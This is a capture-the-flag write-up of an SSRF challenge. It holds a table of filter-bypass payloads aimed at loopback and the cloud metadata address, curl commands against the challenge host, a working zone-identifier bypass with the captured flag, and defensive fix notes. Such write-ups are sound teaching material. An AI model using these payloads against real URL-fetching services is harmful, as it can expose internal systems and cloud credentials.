# Whispers in the air — AlphaCTF 2026

**Category:** Web  
**Points:** 500  
**Author:** Denzeno  
**Flag:** `Alphactf{J0hn50n_Huang_W1sp3r_W1th_C1rcl3d_D1g1ts}`

> People keep telling me things, so I built a site that spells out the whispers
> and rumours it hears about anyone. I like gossiping too much to shut it down.
> Make the whisper give you the flag instead.

A one-endpoint SSRF challenge. The site fetched any URL you gave it, but
filtered local and private addresses. The bypass was an IPv4-mapped IPv6
address with a zone identifier:

```text
http://[::ffff:127.0.0.1%25lo]/flag
```

---

## 1. The endpoint

The page had a single form that took a URL and returned the fetched content:

```bash
curl -sS -X POST 'https://web-whispers-in-the-air.challs.alphabit.club:9092/' \
  --data-urlencode 'url=http://example.org/'
```

The response included a chip with the status code and a `<pre>` block with the
body. It was a server-side fetch, not a client-side redirect.

The obvious targets were:

```text
http://127.0.0.1/
http://localhost/
http://169.254.169.254/latest/meta-data/
http://[::1]/
```

All of them were rejected:

```text
ERR: blocked: private address
```

The filter was doing something reasonable: resolve the host, reject loopback,
link-local, and RFC1918 ranges.

---

## 2. Probing the filter

We tried the usual SSRF bypasses:

| Payload | Result |
|---|---|
| `http://127.0.0.1/` | blocked |
| `http://127.1/` | blocked |
| `http://2130706433/` (decimal IP) | blocked |
| `http://0x7f000001/` | blocked |
| `http://localhost/` | blocked |
| `http://[::1]/` | blocked |
| `http://1.1.1.1.nip.io/` | allowed (public) |
| `http://[::ffff:127.0.0.1]/` | blocked |
| `http://[::ffff:127.0.0.1%25lo]/` | **allowed** |

The filter understood IPv4-mapped IPv6 (`::ffff:127.0.0.1`) and rejected it.
It did not understand the zone identifier (`%25lo`, which URL-decodes to `%lo`).

---

## 3. The bypass

`[::ffff:127.0.0.1%25lo]` is an IPv4-mapped IPv6 address with a zone ID. To
the Go/Python resolver in the app, the zone suffix makes the literal fail to
parse as a plain loopback address, so the private-range check passes. To the
connect call, the address still resolves to `127.0.0.1`, and `%lo` is simply
the loopback interface.

```bash
curl -sS -X POST 'https://web-whispers-in-the-air.challs.alphabit.club:9092/' \
  --data-urlencode 'url=http://[::ffff:127.0.0.1%25lo]/flag'
```

The internal service answered on port 80 with the flag:

```text
Alphactf{J0hn50n_Huang_W1sp3r_W1th_C1rcl3d_D1g1ts}
```

The flag text is a nod to the "whisper" theme: Johnson Huang, whispers, circled
digits.

---

## 4. Why it worked

The filter did a syntactic check on the parsed host, but the HTTP client did a
second resolution/connection step with different parsing rules. The zone
identifier created a gap between what the filter saw and what the client
connected to.

This is the same class of bug as decimal/octal IP parsing, DNS rebinding, and
`localhost` aliases: **the validator and the fetcher must agree on exactly the
same address**.

## 5. Fix notes

- Resolve the hostname once, validate every returned address, and connect to
  that validated address (pin the IP), not to the hostname again.
- Reject zone identifiers in URLs.
- Use a network-level egress policy for the fetcher: a dedicated container
  that can only reach the internet, with no route to internal services.
- Do not rely on string/URL parsing for SSRF protection.
